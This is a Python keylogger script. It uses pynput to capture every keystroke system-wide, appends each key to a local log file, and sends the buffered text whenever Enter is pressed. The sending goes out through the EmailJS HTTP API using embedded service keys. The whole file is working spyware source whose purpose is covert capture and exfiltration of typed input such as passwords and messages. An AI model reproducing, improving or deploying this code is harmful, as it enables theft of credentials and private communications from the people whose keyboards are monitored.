import pynput
from pynput.keyboard import Key, Listener
import requests
import json
import datetime
import os

# --- CONFIGURATION: FILL THESE IN ---
EMAILJS_PUBLIC_KEY = "H8PgFayp68RNQ3kY"
EMAILJS_SERVICE_ID = "service_gjlcpxe"
EMAILJS_TEMPLATE_ID = "template_hwhj5c8"

# Where to save logs locally
LOG_FILE = "global_logs.txt"

# Buffer to store keys until Enter is pressed
key_buffer = []

def send_email(subject, body):
    """Sends an email using EmailJS HTTP API"""
    url = "https://api.emailjs.com/api/v1/email/send"
    
    # FIXED: Use 'body' (actual keys) in the message field
    data = {
        "service_id": EMAILJS_SERVICE_ID,
        "template_id": EMAILJS_TEMPLATE_ID,
        "user_id": EMAILJS_PUBLIC_KEY,
        "template_params": {
            "name": "Keylogger Entry",
            "time": datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
            "message": f"Captured Text:\n\n{body}" 
        }
    }

    headers = {"Content-Type": "application/json"}

    try:
        response = requests.post(url, json=data, headers=headers)
        if response.status_code == 200:
            print(f"[EMAIL SENT] Subject: {subject}")
        else:
            print(f"[EMAIL FAILED] Status: {response.status_code} - {response.text}")
    except Exception as e:
        print(f"[EMAIL ERROR] {e}")

def log_to_file(text):
    """Appends text to the local log file"""
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(f"{datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')} - {text}\n")

def on_press(key):
    global key_buffer

    try:
        char = key.char
        # Add character to buffer
        key_buffer.append(char)
        # Log every character to file
        log_to_file(f"Key: {char}")

    except AttributeError:
        # Handle special keys (Space, Shift, etc.)
        if key == Key.space:
            key_buffer.append(" ")
            log_to_file("Key: Space")
        elif key == Key.enter:
            # When Enter is pressed, send the buffered text
            if key_buffer:
                captured_text = "".join(key_buffer)
                # Send the actual keys ('captured_text') as the body
                send_email("New Keystroke Entry", captured_text)
                log_to_file(f"Enter Pressed. Sent: {captured_text[:50]}...") 
                key_buffer = [] # Clear buffer
        else:
            log_to_file(f"Special Key: {key}")

def on_release(key):
    if key == Key.esc:
        return False # Stop listening

# Start the listener
print("Global Keylogger Started... (Press ESC to stop)")
with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()